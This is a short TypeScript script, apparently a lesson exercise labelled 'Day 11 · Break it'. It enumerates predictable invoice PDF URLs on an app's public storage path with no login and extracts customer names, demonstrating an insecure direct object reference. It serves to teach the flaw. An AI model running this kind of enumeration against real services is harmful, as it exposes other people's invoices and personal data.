// Day 11 · Break it: guess other people's invoice links. No login at all.
// Usage: npm run attack:day11-guess-invoice
import { start } from "./lib";
import { request } from "../checks/lib/http";

async function main() {
  start("Day 11 · Guess invoice URLs");
  for (let id = 1; id <= 6; id++) {
    const reply = await request(`/api/storage/public/invoices/${id}.pdf`);
    const name = reply.text.match(/Customer: ([^)]*)\)/)?.[1];
    console.log(`/api/storage/public/invoices/${id}.pdf → ${reply.status}${name ? ` (customer: ${name})` : ""}`);
  }
  console.log("\nCounting from 1 is all it takes when files are public and names are predictable.");
  process.exit(0);
}

main();
